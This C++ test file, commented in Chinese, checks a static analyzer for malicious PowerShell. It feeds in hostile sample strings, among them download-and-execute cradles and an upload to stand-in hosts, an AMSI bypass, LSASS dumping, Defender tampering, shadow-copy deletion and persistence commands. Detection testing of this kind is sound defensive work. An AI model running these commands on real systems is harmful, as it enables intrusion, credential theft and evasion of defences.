// PS 模块（PowerShell 样本静态分析）的离线自动测试。
//
// 覆盖范围：
//   PS-01 文本解码：UTF-8/UTF-16 BOM、无 BOM 启发式、ANSI 回退、截断、空输入
//   PS-02/03 词法与结构：注释、单双引号、here-string、参数、别名归一化、赋值
//   PS-04 常量求值：字符串拼接、-f、-join、[char]、[Convert]/[Text.Encoding]
//   PS-05 编码层：-EncodedCommand 的 base64 → UTF-16LE，多层递归与预算
//   PS-06 规则：执行、下载、持久化、防御规避、凭据、横向、侦察、载荷、外传、混淆
//   PS-07 指示物：URL/IPv4/域名/注册表/文件路径/哈希，层号与 UTF-16 偏移
//   结论层：空输入不是"安全"、覆盖不足不得冒充"未发现差异"、没有 score
//
// 夹具全部由本文件构造，期望值写成手算常量，不调用被测代码算期望。

#include "TestSupport.h"

#include "../shared/evidence/PowerShellScriptAnalysis.h"

#include <cstdint>
#include <string>
#include <string_view>
#include <vector>

namespace {

using namespace Ksword::Evidence;

std::vector<std::uint8_t> Bytes(const std::string_view text) {
    return std::vector<std::uint8_t>(text.begin(), text.end());
}

ScriptAnalysisResult Analyze(const std::string_view text,
                             const ScriptAnalysisOptions& options = ScriptAnalysisOptions()) {
    return AnalyzePowerShellScript(Bytes(text), options);
}

std::vector<std::uint8_t> Utf16LeBytes(const std::u16string_view text, const bool withBom) {
    std::vector<std::uint8_t> bytes;
    if (withBom) {
        bytes.push_back(0xFFU);
        bytes.push_back(0xFEU);
    }
    for (const char16_t unit : text) {
        bytes.push_back(static_cast<std::uint8_t>(unit & 0xFFU));
        bytes.push_back(static_cast<std::uint8_t>((unit >> 8U) & 0xFFU));
    }
    return bytes;
}

std::vector<std::uint8_t> Utf16BeBytes(const std::u16string_view text, const bool withBom) {
    std::vector<std::uint8_t> bytes;
    if (withBom) {
        bytes.push_back(0xFEU);
        bytes.push_back(0xFFU);
    }
    for (const char16_t unit : text) {
        bytes.push_back(static_cast<std::uint8_t>((unit >> 8U) & 0xFFU));
        bytes.push_back(static_cast<std::uint8_t>(unit & 0xFFU));
    }
    return bytes;
}

std::string Base64Encode(const std::vector<std::uint8_t>& bytes) {
    static constexpr char kTable[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    std::string out;
    std::size_t index = 0;
    while (index + 2 < bytes.size()) {
        const std::uint32_t block = (static_cast<std::uint32_t>(bytes[index]) << 16U)
            | (static_cast<std::uint32_t>(bytes[index + 1]) << 8U)
            | static_cast<std::uint32_t>(bytes[index + 2]);
        out.push_back(kTable[(block >> 18U) & 0x3FU]);
        out.push_back(kTable[(block >> 12U) & 0x3FU]);
        out.push_back(kTable[(block >> 6U) & 0x3FU]);
        out.push_back(kTable[block & 0x3FU]);
        index += 3;
    }
    if (index + 1 == bytes.size()) {
        const std::uint32_t block = static_cast<std::uint32_t>(bytes[index]) << 16U;
        out.push_back(kTable[(block >> 18U) & 0x3FU]);
        out.push_back(kTable[(block >> 12U) & 0x3FU]);
        out.push_back('=');
        out.push_back('=');
    } else if (index + 2 == bytes.size()) {
        const std::uint32_t block = (static_cast<std::uint32_t>(bytes[index]) << 16U)
            | (static_cast<std::uint32_t>(bytes[index + 1]) << 8U);
        out.push_back(kTable[(block >> 18U) & 0x3FU]);
        out.push_back(kTable[(block >> 12U) & 0x3FU]);
        out.push_back(kTable[(block >> 6U) & 0x3FU]);
        out.push_back('=');
    }
    return out;
}

std::string EncodedCommandPayload(const std::u16string_view text) {
    return Base64Encode(Utf16LeBytes(text, false));
}

const ScriptFinding* FindFinding(const ScriptAnalysisResult& result, const std::string_view ruleId,
                                 const std::uint32_t layer = 0xFFFFFFFFU) {
    for (const ScriptFinding& finding : result.findings) {
        if (finding.ruleId == ruleId && (layer == 0xFFFFFFFFU || finding.layer == layer)) {
            return &finding;
        }
    }
    return nullptr;
}

const ScriptIoc* FindIoc(const ScriptAnalysisResult& result, const ScriptIocKind kind,
                         const std::string_view value) {
    for (const ScriptIoc& ioc : result.iocs) {
        if (ioc.kind == kind && ioc.value == value) {
            return &ioc;
        }
    }
    return nullptr;
}

// ---------------------------------------------------------------------------
// PS-01 文本解码
// ---------------------------------------------------------------------------

void TestUtf8Decoding(KswordTests::Suite& suite) {
    const std::string script = "Write-Host '中文'";
    const ScriptAnalysisResult result = Analyze(script);
    suite.expect(result.source.encoding == ScriptTextEncoding::Utf8, L"utf8 without BOM detected");
    suite.expect(result.source.hadBom == false, L"utf8 without BOM reports no BOM");
    suite.expect(result.source.text.size() == 15U, L"utf8 text units count is hand-counted");
    suite.expect(result.source.replacementCount == 0U, L"valid utf8 has no replacement");
    suite.expect(result.conclusion == AnalysisConclusion::NoDifferenceObserved, L"utf8 benign has no difference");

    std::vector<std::uint8_t> bom = {0xEFU, 0xBBU, 0xBFU};
    const std::string payload = "Invoke-Expression 'calc'";
    bom.insert(bom.end(), payload.begin(), payload.end());
    const ScriptAnalysisResult withBom = AnalyzePowerShellScript(bom);
    suite.expect(withBom.source.encoding == ScriptTextEncoding::Utf8Bom, L"utf8 BOM detected");
    suite.expect(withBom.source.hadBom, L"utf8 BOM flag set");
    suite.expect(withBom.source.text.size() == payload.size(), L"utf8 BOM stripped before lexing");
    suite.expect(withBom.source.text.substr(0, 5) == u"Invok", L"utf8 BOM prefix removed");
}

void TestUtf16Decoding(KswordTests::Suite& suite) {
    const std::u16string text = u"iex 'calc'";
    const ScriptAnalysisResult le = AnalyzePowerShellScript(Utf16LeBytes(text, true));
    suite.expect(le.source.encoding == ScriptTextEncoding::Utf16Le, L"utf16le BOM detected");
    suite.expect(le.source.text == text, L"utf16le text round-trips");
    suite.expect(FindFinding(le, "ps.exec.invoke-expression") != nullptr, L"utf16le content is analyzed");

    const ScriptAnalysisResult be = AnalyzePowerShellScript(Utf16BeBytes(text, true));
    suite.expect(be.source.encoding == ScriptTextEncoding::Utf16Be, L"utf16be BOM detected");
    suite.expect(be.source.text == text, L"utf16be text round-trips");

    // 无 BOM 的 UTF-16LE：ASCII 文本一半字节是 0。
    const ScriptAnalysisResult heuristic = AnalyzePowerShellScript(Utf16LeBytes(text, false));
    suite.expect(heuristic.source.encoding == ScriptTextEncoding::Utf16Le, L"utf16le heuristic without BOM");
    suite.expect(heuristic.source.text == text, L"utf16le heuristic text round-trips");

    std::vector<std::uint8_t> odd = Utf16LeBytes(text, false);
    odd.push_back(0x41U);
    const ScriptAnalysisResult oddResult = AnalyzePowerShellScript(odd);
    suite.expect(oddResult.source.oddTrailingByte, L"odd utf16 trailing byte is recorded");
    suite.expect(!oddResult.coverage.complete(), L"odd trailing byte breaks complete coverage");
    suite.expect(oddResult.source.text == text, L"odd trailing byte is dropped without corrupting text");
}

void TestAnsiFallbackAndLimits(KswordTests::Suite& suite) {
    // 非法 UTF-8：0xC4 0xE3 是 GBK 的"你"，不是合法 UTF-8。
    std::vector<std::uint8_t> ansi = {'W', 'r', 'i', 't', 'e', '-', 'H', 'o', 's', 't', ' ', 0xC4U, 0xE3U};
    const ScriptAnalysisResult fallback = AnalyzePowerShellScript(ansi);
    suite.expect(fallback.source.encoding == ScriptTextEncoding::AnsiBytes, L"invalid utf8 falls back to ansi bytes");
    suite.expect(fallback.source.text.size() == ansi.size(), L"ansi fallback keeps one unit per byte");

    ScriptAnalysisOptions options;
    options.maxInputBytes = 10U;
    const ScriptAnalysisResult truncated = Analyze("Invoke-Expression 'calc'", options);
    suite.expect(truncated.source.truncated, L"input truncation flag");
    suite.expect(truncated.collection.status == CollectionStatus::Partial, L"truncation reports partial collection");
    suite.expect(truncated.conclusion == AnalysisConclusion::Indeterminate, L"truncated without findings is indeterminate");
    suite.expect(!truncated.coverage.complete(), L"truncated coverage is not complete");

    const ScriptAnalysisResult empty = AnalyzePowerShellScript(std::vector<std::uint8_t>());
    suite.expect(empty.source.encoding == ScriptTextEncoding::Empty, L"empty input encoding");
    suite.expect(empty.conclusion == AnalysisConclusion::NoEvidence, L"empty input is NoEvidence, not clean");
}

// ---------------------------------------------------------------------------
// PS-02/03 词法与结构：不该命中的场景
// ---------------------------------------------------------------------------

void TestFalsePositives(KswordTests::Suite& suite) {
    struct Case final {
        const char* name;
        const char* script;
    };
    const Case cases[] = {
        {"double-quoted string", "Write-Host \"Invoke-Expression and DownloadString\""},
        {"single-quoted string", "Write-Output 'Invoke-Expression'"},
        {"here-string", "$x = @'\nInvoke-Expression 'calc'\n'@\nWrite-Output $x"},
        {"line comment", "# Invoke-Expression and http://evil.example.com/a\nWrite-Host ok"},
        {"block comment", "<#\nInvoke-Expression\nDownloadString\n#>\nWrite-Host ok"},
        {"empty assignment", "$x = 'Invoke-Expression'"},
        {"benign pipeline", "Get-Service | Where-Object { $_.Status -eq 'Running' }"},
        {"unknown variable", "& $cmd 'calc'"},
        {"benign run key write", "New-ItemProperty -Path 'HKCU:\\Software\\Test' -Name A -Value B"},
        {"certutil hash", "certutil -hashfile .\\a.bin SHA256"},
        {"query wmi filter", "Get-WmiObject -Class __EventFilter"},
    };
    for (const Case& item : cases) {
        const ScriptAnalysisResult result = Analyze(item.script);
        suite.expect(result.findings.empty(), L"false-positive guard has no finding");
        suite.expect(result.conclusion != AnalysisConclusion::DifferenceObserved,
                     L"false-positive guard is not DifferenceObserved");
        (void)item;
    }
}

void TestStructureBasics(KswordTests::Suite& suite) {
    const ScriptAnalysisResult aliases = Analyze("iex 'calc'");
    const ScriptFinding* iex = FindFinding(aliases, "ps.exec.invoke-expression");
    suite.expect(iex != nullptr, L"iex alias normalized to invoke-expression");
    if (iex != nullptr) {
        suite.expect(iex->evidence == "iex", L"iex evidence keeps raw command text");
        suite.expect(iex->basis == ScriptFindingBasis::Command, L"iex basis is command");
        suite.expect(iex->classification == ScriptBehaviorClass::Suspicious, L"iex class is suspicious");
    }

    // 参数只按词法切分：-Path 不是命令，不需要报。
    const ScriptAnalysisResult paths = Analyze("Get-ChildItem -Path C:\\Windows -Recurse");
    suite.expect(paths.findings.empty(), L"plain path arguments produce no finding");

    // 字符串里的 $ 不当变量展开成命令。
    const ScriptAnalysisResult literalDollar = Analyze("Write-Host '& $cmd'");
    suite.expect(literalDollar.findings.empty(), L"literal dollar in single-quoted string is inert");
}

// ---------------------------------------------------------------------------
// PS-06 规则
// ---------------------------------------------------------------------------

void TestExecutionRules(KswordTests::Suite& suite) {
    const ScriptAnalysisResult iex = Analyze("Invoke-Expression 'calc'");
    const ScriptFinding* finding = FindFinding(iex, "ps.exec.invoke-expression");
    suite.expect(finding != nullptr, L"invoke-expression rule fires");
    if (finding != nullptr) {
        suite.expect(finding->offset == 0U, L"invoke-expression offset is 0");
        suite.expect(finding->length == 17U, L"invoke-expression length is 17");
        suite.expect(finding->evidence == "Invoke-Expression", L"invoke-expression evidence text");
        suite.expect(finding->category == ScriptBehaviorCategory::Execution, L"invoke-expression category");
    }

    const ScriptAnalysisResult backtick = Analyze("Inv`oke-Expression 'calc'");
    suite.expect(FindFinding(backtick, "ps.obfuscation.backtick-command") != nullptr,
                 L"backtick command obfuscation recorded");
    suite.expect(FindFinding(backtick, "ps.exec.invoke-expression") != nullptr,
                 L"backtick command still resolves to invoke-expression");

    const ScriptAnalysisResult concat = Analyze("& ('Inv'+'oke-Expression') 'calc'");
    const ScriptFinding* dynamic = FindFinding(concat, "ps.exec.dynamic-command");
    suite.expect(dynamic != nullptr, L"concatenated command name is dynamic");
    if (dynamic != nullptr) {
        suite.expect(dynamic->evidence == "invoke-expression", L"decoded command evidence");
    }
    suite.expect(FindFinding(concat, "ps.obfuscation.string-concatenation") != nullptr,
                 L"string concatenation obfuscation recorded");
    suite.expect(FindFinding(concat, "ps.exec.invoke-expression") != nullptr,
                 L"concatenated command resolves to invoke-expression");

    const ScriptAnalysisResult charCode = Analyze("& ([char]73+[char]69+[char]88) 'calc'");
    suite.expect(FindFinding(charCode, "ps.obfuscation.character-code") != nullptr,
                 L"character-code construction recorded");
    suite.expect(FindFinding(charCode, "ps.exec.invoke-expression") != nullptr,
                 L"character-code construction resolves to iex");

    const ScriptAnalysisResult hidden = Analyze(
        "powershell.exe -NoP -WindowStyle Hidden -ExecutionPolicy Bypass -File .\\a.ps1");
    suite.expect(FindFinding(hidden, "ps.exec.hidden-window") != nullptr, L"hidden window parameter");
    suite.expect(FindFinding(hidden, "ps.exec.execution-policy-bypass") != nullptr,
                 L"execution policy bypass parameter");
}

void TestEncodedCommand(KswordTests::Suite& suite) {
    const std::string payload = EncodedCommandPayload(u"IEX (New-Object Net.WebClient).DownloadString('http://bad.example.net/p.ps1')");
    const std::string script = "powershell.exe -NoP -EncodedCommand " + payload;
    const ScriptAnalysisResult result = Analyze(script);
    suite.expect(FindFinding(result, "ps.exec.encoded-command") != nullptr, L"encoded command parameter");
    suite.expect(result.layers.size() == 1U, L"encoded command produces one layer");
    if (!result.layers.empty()) {
        suite.expect(result.layers[0].kind == ScriptDecodeKind::EncodedCommand, L"layer kind");
        suite.expect(result.layers[0].depth == 1U, L"layer depth is 1");
        suite.expect(result.layers[0].text == u"IEX (New-Object Net.WebClient).DownloadString('http://bad.example.net/p.ps1')",
                     L"layer text decodes UTF-16LE");
        suite.expect(result.layers[0].textUnits == 77U, L"layer text units are hand-counted");
        suite.expect(result.layers[0].preview.find("IEX") == 0U, L"layer preview starts with decoded text");
    }
    suite.expect(FindFinding(result, "ps.exec.invoke-expression", 1U) != nullptr, L"decoded IEX at layer 1");
    suite.expect(FindFinding(result, "ps.download.web-request", 1U) != nullptr, L"decoded download at layer 1");
    suite.expect(FindFinding(result, "ps.download.cradle", 1U) != nullptr, L"decoded download cradle at layer 1");
    suite.expect(FindIoc(result, ScriptIocKind::Url, "http://bad.example.net/p.ps1") != nullptr,
                 L"decoded URL IOC at layer 1");

    // 嵌套两层：解码文本里再出现 -enc。
    const std::string inner = EncodedCommandPayload(u"Invoke-Expression 'calc'");
    const std::string nestedPayload = EncodedCommandPayload(std::u16string(u"powershell -enc ") + std::u16string(inner.begin(), inner.end()));
    const ScriptAnalysisResult nested = Analyze("powershell -enc " + nestedPayload);
    suite.expect(nested.layers.size() == 2U, L"nested encoded command two layers");
    suite.expect(FindFinding(nested, "ps.exec.encoded-command", 1U) != nullptr, L"inner encoded command at layer 1");
    suite.expect(FindFinding(nested, "ps.exec.invoke-expression", 2U) != nullptr, L"innermost IEX at layer 2");

    // 非法 base64 只记失败，不产生层。
    const ScriptAnalysisResult invalid = Analyze("powershell -EncodedCommand \"!!!!not-base64!!!!\"");
    suite.expect(invalid.layers.empty(), L"invalid base64 produces no layer");
    suite.expect(invalid.coverage.decodeFailures == 1U, L"invalid base64 counted as decode failure");
    suite.expect(!invalid.coverage.complete(), L"decode failure breaks complete coverage");

    // 层数预算：maxDecodeDepth=1 时第二层不再展开。
    std::u16string chain = u"Invoke-Expression 'calc'";
    for (int depth = 0; depth < 3; ++depth) {
        const std::string encoded = EncodedCommandPayload(chain);
        chain = u"powershell -enc " + std::u16string(encoded.begin(), encoded.end());
    }
    ScriptAnalysisOptions options;
    options.maxDecodeDepth = 1U;
    const ScriptAnalysisResult limited = AnalyzePowerShellScript(
        Bytes(std::string(chain.begin(), chain.end())), options);
    suite.expect(limited.layers.size() == 1U, L"decode depth budget stops recursion");
    suite.expect(limited.coverage.decodeLimited, L"decode depth budget is reported");
}

void TestPersistenceAndDefenseRules(KswordTests::Suite& suite) {
    const ScriptAnalysisResult runKey = Analyze(
        "New-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' "
        "-Name Updater -Value 'C:\\Users\\Public\\a.exe'");
    const ScriptFinding* run = FindFinding(runKey, "ps.persistence.registry-run");
    suite.expect(run != nullptr, L"registry run key persistence");
    if (run != nullptr) {
        suite.expect(run->classification == ScriptBehaviorClass::HighRisk, L"run key is high risk");
    }
    suite.expect(FindIoc(runKey, ScriptIocKind::FilePath, "C:\\Users\\Public\\a.exe") != nullptr,
                 L"run key payload path IOC");

    suite.expect(FindFinding(Analyze("schtasks /create /tn Updater /tr C:\\a.exe /sc onlogon"),
                             "ps.persistence.scheduled-task") != nullptr,
                 L"schtasks /create persistence");
    suite.expect(FindFinding(Analyze("sc.exe create Evil binPath= C:\\a.exe"),
                             "ps.persistence.service") != nullptr,
                 L"sc create service persistence");
    suite.expect(FindFinding(Analyze("Register-ScheduledTask -TaskName Updater -Action $a"),
                             "ps.persistence.scheduled-task") != nullptr,
                 L"register-scheduledtask persistence");

    suite.expect(FindFinding(Analyze("vssadmin delete shadows /all /quiet"),
                             "ps.defense.shadow-copy-delete") != nullptr,
                 L"shadow copy deletion");
    suite.expect(FindFinding(Analyze("wevtutil cl Security"), "ps.defense.log-clear") != nullptr,
                 L"wevtutil clear log");
    suite.expect(FindFinding(Analyze("Clear-EventLog -LogName Security"), "ps.defense.log-clear") != nullptr,
                 L"clear-eventlog");
    suite.expect(FindFinding(Analyze("Add-MpPreference -ExclusionPath 'C:\\Users\\Public'"),
                             "ps.defense.defender-tamper") != nullptr,
                 L"defender exclusion");
    suite.expect(FindFinding(Analyze("Set-MpPreference -DisableRealtimeMonitoring $true"),
                             "ps.defense.defender-tamper") != nullptr,
                 L"defender realtime disable");

    const ScriptAnalysisResult wmi = Analyze(
        "$f = Set-WmiInstance -Class __EventFilter -Arguments @{Name='x'}; "
        "$c = Set-WmiInstance -Class CommandLineEventConsumer -Arguments @{Name='y'}");
    suite.expect(FindFinding(wmi, "ps.persistence.wmi-subscription") != nullptr,
                 L"wmi subscription with consumer");
}

void TestCredentialAndPayloadRules(KswordTests::Suite& suite) {
    suite.expect(FindFinding(Analyze("Invoke-Mimikatz -DumpCreds"), "ps.credential.mimikatz") != nullptr,
                 L"invoke-mimikatz");
    const ScriptAnalysisResult lsass = Analyze("$p = Get-Process lsass; procdump -ma $p.Id C:\\d.dmp");
    suite.expect(FindFinding(lsass, "ps.credential.lsass-access") != nullptr,
                 L"procdump lsass across commands");

    const ScriptAnalysisResult assembly = Analyze(
        "$bytes=[Convert]::FromBase64String('AAAA'); [Reflection.Assembly]::Load($bytes)");
    suite.expect(FindFinding(assembly, "ps.payload.reflective-load") != nullptr,
                 L"reflection assembly load");

    const ScriptAnalysisResult pinvoke = Analyze(
        "Add-Type -TypeDefinition @'\n"
        "[DllImport(\"kernel32\")] static extern IntPtr VirtualAlloc(...);\n"
        "[DllImport(\"kernel32\")] static extern bool WriteProcessMemory(...);\n"
        "'@");
    suite.expect(FindFinding(pinvoke, "ps.payload.pinvoke-memory") != nullptr,
                 L"pinvoke memory pair in one here-string");

    const ScriptAnalysisResult single = Analyze(
        "Add-Type -TypeDefinition '[DllImport(\"kernel32\")] static extern IntPtr VirtualAlloc(...);'");
    suite.expect(FindFinding(single, "ps.payload.pinvoke-native") != nullptr,
                 L"single native declaration is suspicious");
    suite.expect(FindFinding(single, "ps.payload.pinvoke-memory") == nullptr,
                 L"single native declaration is not high-risk pair");

    suite.expect(FindFinding(Analyze("$wc = New-Object Net.WebClient; $wc.UploadFile('http://x.example.com/u','C:\\a.txt')"),
                             "ps.exfil.upload") != nullptr,
                 L"webclient upload");
    suite.expect(FindFinding(Analyze("Get-ADUser -Filter * -Properties *"),
                             "ps.discovery.domain-recon") != nullptr,
                 L"domain reconnaissance");
    suite.expect(FindFinding(Analyze("mshta http://x.example.com/a.hta"), "ps.exec.lolbin") != nullptr,
                 L"lolbin execution");
    suite.expect(FindFinding(Analyze("New-PSSession -ComputerName dc01"),
                             "ps.lateral.remote-session") != nullptr,
                 L"remote powershell session");
    suite.expect(FindFinding(Analyze("systeminfo | Out-String"),
                             "ps.discovery.host-recon") != nullptr,
                 L"host reconnaissance");
}

void TestDownloadRulesAndIocs(KswordTests::Suite& suite) {
    const ScriptAnalysisResult cradle = Analyze(
        "iex (New-Object Net.WebClient).DownloadString('http://evil.example.com/a.ps1')");
    const ScriptFinding* download = FindFinding(cradle, "ps.download.web-request");
    suite.expect(download != nullptr, L"downloadstring method is download");
    if (download != nullptr) {
        suite.expect(download->evidence == "DownloadString", L"download method evidence");
    }
    const ScriptFinding* combined = FindFinding(cradle, "ps.download.cradle");
    suite.expect(combined != nullptr, L"download plus iex is a cradle");
    if (combined != nullptr) {
        suite.expect(combined->classification == ScriptBehaviorClass::HighRisk, L"cradle is high risk");
    }
    suite.expect(FindIoc(cradle, ScriptIocKind::Url, "http://evil.example.com/a.ps1") != nullptr,
                 L"url IOC");
    suite.expect(FindIoc(cradle, ScriptIocKind::Domain, "evil.example.com") != nullptr,
                 L"domain IOC from URL host");

    const ScriptAnalysisResult ipv4 = Analyze("$u='http://10.20.30.40:8080/a'; Invoke-WebRequest $u");
    suite.expect(FindIoc(ipv4, ScriptIocKind::Ipv4, "10.20.30.40") != nullptr, L"ipv4 IOC");
    const ScriptAnalysisResult badIp = Analyze("Write-Host '999.1.1.1'");
    suite.expect(FindIoc(badIp, ScriptIocKind::Ipv4, "999.1.1.1") == nullptr, L"invalid ipv4 rejected");

    const ScriptAnalysisResult filePaths = Analyze(
        "$a='C:\\Users\\Public\\a.exe'; $b='\\\\server\\share\\b.dll'");
    suite.expect(FindIoc(filePaths, ScriptIocKind::FilePath, "C:\\Users\\Public\\a.exe") != nullptr,
                 L"drive path IOC");
    suite.expect(FindIoc(filePaths, ScriptIocKind::FilePath, "\\\\server\\share\\b.dll") != nullptr,
                 L"unc path IOC");

    const std::string hash = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";
    const ScriptAnalysisResult hashes = Analyze("$h='" + hash + "'");
    suite.expect(FindIoc(hashes, ScriptIocKind::Hash, hash) != nullptr, L"sha256 IOC");
    suite.expect(FindIoc(Analyze("Write-Host 'z" + hash + "'"), ScriptIocKind::Hash, hash) == nullptr,
                 L"hash needs a left token boundary");
    suite.expect(FindIoc(Analyze("Write-Host '" + hash + "z'"), ScriptIocKind::Hash, hash) == nullptr,
                 L"hash needs a right token boundary");

    const ScriptAnalysisResult registry = Analyze("$p='HKLM:\\SYSTEM\\CurrentControlSet\\Services\\x'");
    suite.expect(FindIoc(registry, ScriptIocKind::RegistryPath,
                         "HKLM:\\SYSTEM\\CurrentControlSet\\Services\\x") != nullptr,
                 L"registry path IOC");

    const ScriptAnalysisResult duplicate = Analyze(
        "$a='http://x.example.com/1'; $b='http://x.example.com/1'");
    std::size_t urlCount = 0;
    for (const ScriptIoc& ioc : duplicate.iocs) {
        if (ioc.kind == ScriptIocKind::Url) {
            ++urlCount;
        }
    }
    suite.expect(urlCount == 1U, L"duplicate urls are deduplicated");
}

void TestAmsiAndObfuscation(KswordTests::Suite& suite) {
    const ScriptAnalysisResult amsi = Analyze(
        "$a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); "
        "$a.GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)");
    suite.expect(FindFinding(amsi, "ps.defense.amsi-bypass") != nullptr, L"amsi bypass indicators");

    const std::string blob(120U, 'A');
    const ScriptAnalysisResult base64 = Analyze("$x='" + blob + "'");
    suite.expect(FindFinding(base64, "ps.obfuscation.base64-literal") != nullptr,
                 L"long base64 literal");
    suite.expect(!base64.indicators.empty(), L"long base64 indicator recorded");
}

// ---------------------------------------------------------------------------
// PS-04 常量求值
// ---------------------------------------------------------------------------

void TestConstantEvaluation(KswordTests::Suite& suite) {
    const ScriptAnalysisResult simple = Analyze("$x = 'Invoke-Expression'; & $x 'calc'");
    suite.expect(FindFinding(simple, "ps.exec.invoke-expression") != nullptr,
                 L"single constant variable resolves as command");
    suite.expect(FindFinding(simple, "ps.obfuscation.string-concatenation") == nullptr,
                 L"single variable is not string concatenation");

    const ScriptAnalysisResult reassigned = Analyze(
        "$x = 'Write-Output'; $x = 'Invoke-Expression'; & $x 'calc'");
    suite.expect(FindFinding(reassigned, "ps.exec.invoke-expression") == nullptr,
                 L"reassigned variable is not treated as constant");

    const std::string decodedScript = "IEX (New-Object Net.WebClient).DownloadString('http://a.b/c')";
    const std::string payload = Base64Encode(Bytes(decodedScript));
    const ScriptAnalysisResult decoded = Analyze(
        "$x = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('" + payload + "')); & $x");
    suite.expect(decoded.layers.size() == 1U, L"base64 decoded script becomes a layer");
    if (!decoded.layers.empty()) {
        suite.expect(decoded.layers[0].kind == ScriptDecodeKind::VariableSubstitution,
                     L"base64 decoded script layer kind");
    }
    suite.expect(FindFinding(decoded, "ps.exec.invoke-expression", 1U) != nullptr,
                 L"decoded script layer IEX");

    const ScriptAnalysisResult format = Analyze("& ('{0}{1}' -f 'Inv','oke-Expression') 'calc'");
    suite.expect(FindFinding(format, "ps.exec.dynamic-command") != nullptr,
                 L"format string command is dynamic");
    suite.expect(FindFinding(format, "ps.exec.invoke-expression") != nullptr,
                 L"format string command resolves to invoke-expression");

    const ScriptAnalysisResult join = Analyze("$c = [char[]](73,69,88); & (-join $c) 'calc'");
    suite.expect(FindFinding(join, "ps.exec.invoke-expression") != nullptr,
                 L"char array joined into command");
}

// ---------------------------------------------------------------------------
// 覆盖与结论
// ---------------------------------------------------------------------------

void TestCoverageAndConclusion(KswordTests::Suite& suite) {
    const ScriptAnalysisResult benign = Analyze("Get-Service | Where-Object { $_.Status -eq 'Running' }");
    suite.expect(benign.conclusion == AnalysisConclusion::NoDifferenceObserved,
                 L"benign script is NoDifferenceObserved");
    suite.expect(benign.coverage.complete(), L"benign script coverage is complete");

    const ScriptAnalysisResult unterminated = Analyze("Write-Host 'abc");
    suite.expect(unterminated.coverage.unterminatedConstructs == 1U, L"unterminated string counted");
    suite.expect(!unterminated.coverage.complete(), L"unterminated string breaks coverage");
    suite.expect(unterminated.conclusion == AnalysisConclusion::Indeterminate,
                 L"unterminated string without finding is indeterminate");

    const ScriptAnalysisResult block = Analyze("<# unclosed comment\nInvoke-Expression 'calc'");
    suite.expect(block.coverage.unterminatedConstructs == 1U, L"unterminated block comment counted");
    suite.expect(block.conclusion == AnalysisConclusion::Indeterminate,
                 L"unterminated block comment can still hide code");

    ScriptAnalysisOptions findingLimit;
    findingLimit.maxFindings = 1U;
    const ScriptAnalysisResult limited = Analyze(
        "whoami; systeminfo; nltest", findingLimit);
    suite.expect(limited.findings.size() == 1U, L"finding limit truncates list");
    suite.expect(limited.coverage.findingsLimited, L"finding limit is reported");
    suite.expect(limited.conclusion == AnalysisConclusion::DifferenceObserved,
                 L"finding limit still reports observed difference");

    ScriptAnalysisOptions iocLimit;
    iocLimit.maxIocs = 1U;
    const ScriptAnalysisResult iocLimited = Analyze(
        "Write-Host 'http://a.example.com/1 http://b.example.com/2'", iocLimit);
    suite.expect(iocLimited.iocs.size() == 1U, L"ioc limit truncates list");
    suite.expect(iocLimited.coverage.iocsLimited, L"ioc limit is reported");
    suite.expect(!iocLimited.coverage.complete(), L"ioc limit breaks coverage");

    const ScriptAnalysisResult text = AnalyzePowerShellText(u"Invoke-Expression 'calc'");
    suite.expect(FindFinding(text, "ps.exec.invoke-expression") != nullptr,
                 L"analyze utf16 text directly");
    suite.expect(text.source.encoding == ScriptTextEncoding::TextOnly,
                 L"text input is not mislabeled as utf8");
    suite.expect(text.source.sourceBytes == 0U, L"text input reports no source bytes");
}

// ---------------------------------------------------------------------------
// JSON 与规则目录
// ---------------------------------------------------------------------------

void TestJsonAndCatalog(KswordTests::Suite& suite) {
    const ScriptAnalysisResult result = Analyze("iex 'calc'");
    const JsonValue json = BuildPowerShellAnalysisJson(result);
    const std::string text = WriteJson(json, false);
    suite.expect(text.find("\"ruleId\":\"ps.exec.invoke-expression\"") != std::string::npos,
                 L"json contains rule id");
    suite.expect(text.find("\"title\":\"Dynamic expression execution") != std::string::npos,
                 L"json contains rule title");
    suite.expect(text.find("\"conclusion\":\"DifferenceObserved\"") != std::string::npos,
                 L"json contains conclusion");
    suite.expect(text.find("Invoke-Expression 'calc'") == std::string::npos,
                 L"json does not embed the script body");
    suite.expect(text.find("\"complete\":true") != std::string::npos,
                 L"json contains coverage completeness");

    const std::span<const ScriptRuleInfo> catalog = ScriptRuleCatalog();
    suite.expect(catalog.size() == 29U, L"rule catalog size is hand-counted");
    bool unique = true;
    for (std::size_t i = 0; i < catalog.size(); ++i) {
        for (std::size_t j = i + 1; j < catalog.size(); ++j) {
            if (catalog[i].id == catalog[j].id) {
                unique = false;
            }
        }
    }
    suite.expect(unique, L"rule ids are unique");
    for (const ScriptFinding& finding : result.findings) {
        bool found = false;
        for (const ScriptRuleInfo& rule : catalog) {
            if (rule.id == finding.ruleId) {
                found = true;
                break;
            }
        }
        suite.expect(found, L"every finding rule id is in catalog");
    }
}

} // namespace

int RunPowerShellScriptAnalysisTests() {
    KswordTests::Suite suite(L"PS powershell script analysis");
    TestUtf8Decoding(suite);
    TestUtf16Decoding(suite);
    TestAnsiFallbackAndLimits(suite);
    TestFalsePositives(suite);
    TestStructureBasics(suite);
    TestExecutionRules(suite);
    TestEncodedCommand(suite);
    TestPersistenceAndDefenseRules(suite);
    TestCredentialAndPayloadRules(suite);
    TestDownloadRulesAndIocs(suite);
    TestAmsiAndObfuscation(suite);
    TestConstantEvaluation(suite);
    TestCoverageAndConclusion(suite);
    TestJsonAndCatalog(suite);
    suite.report();
    return suite.failures();
}
